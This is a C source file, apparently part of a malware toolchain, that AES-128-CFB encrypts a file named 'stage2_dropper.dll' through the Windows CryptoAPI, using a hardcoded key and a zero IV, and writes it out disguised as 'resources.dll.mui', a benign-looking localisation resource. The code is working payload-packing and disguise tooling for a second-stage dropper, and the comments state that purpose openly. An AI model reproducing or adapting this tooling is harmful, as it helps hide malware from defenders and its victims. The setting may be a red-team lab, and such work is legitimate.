// utils.c - Utility for AES-128-CFB encryption
// For encrypting stage2_dropper.dll as resources.dll.mui
#include <windows.h>
#include <wincrypt.h>
#include <stdio.h>
#include <string.h>

#define AES_KEY "JACOBTHREATSPACE"
#define AES_KEYLEN 16
#define AES_IVLEN 16

int aes_encrypt(const unsigned char* in, DWORD in_len, unsigned char* out, DWORD* out_len, const unsigned char* key, const unsigned char* iv) {
    HCRYPTPROV hProv = 0;
    HCRYPTKEY hKey = 0;
    HCRYPTHASH hHash = 0;
    int ret = 0;
    BYTE keybuf[AES_KEYLEN];
    memcpy(keybuf, key, AES_KEYLEN);
    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) goto cleanup;
    if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash)) goto cleanup;
    if (!CryptHashData(hHash, keybuf, AES_KEYLEN, 0)) goto cleanup;
    if (!CryptDeriveKey(hProv, CALG_AES_128, hHash, 0, &hKey)) goto cleanup;
    DWORD mode = CRYPT_MODE_CFB;
    if (!CryptSetKeyParam(hKey, KP_MODE, (BYTE*)&mode, 0)) goto cleanup;
    if (!CryptSetKeyParam(hKey, KP_IV, (BYTE*)iv, 0)) goto cleanup;
    memcpy(out, in, in_len);
    *out_len = in_len;
    if (!CryptEncrypt(hKey, 0, TRUE, 0, out, out_len, in_len)) goto cleanup;
    ret = 1;
cleanup:
    if (hHash) CryptDestroyHash(hHash);
    if (hKey) CryptDestroyKey(hKey);
    if (hProv) CryptReleaseContext(hProv, 0);
    return ret;
}

// Example usage: encrypt a file
int main(int argc, char* argv[]) {
    if (argc != 3) {
        printf("Usage: %s <input_file> <output_file>\n", argv[0]);
        return 1;
    }
    FILE* f = fopen(argv[1], "rb");
    if (!f) { printf("Failed to open input file\n"); return 1; }
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    unsigned char* inbuf = (unsigned char*)malloc(sz);
    fread(inbuf, 1, sz, f);
    fclose(f);
    unsigned char* outbuf = (unsigned char*)malloc(sz + 32);
    DWORD outlen = sz;
    unsigned char key[AES_KEYLEN] = {0};
    memcpy(key, AES_KEY, AES_KEYLEN);
    unsigned char iv[AES_IVLEN] = {0}; // For demo, IV is all zero
    if (!aes_encrypt(inbuf, sz, outbuf, &outlen, key, iv)) {
        printf("AES encryption failed\n");
        free(inbuf); free(outbuf);
        return 1;
    }
    f = fopen(argv[2], "wb");
    if (!f) { printf("Failed to open output file\n"); free(inbuf); free(outbuf); return 1; }
    fwrite(outbuf, 1, outlen, f);
    fclose(f);
    free(inbuf); free(outbuf);
    printf("Encrypted %ld bytes to %ld bytes.\n", sz, outlen);
    return 0;
}
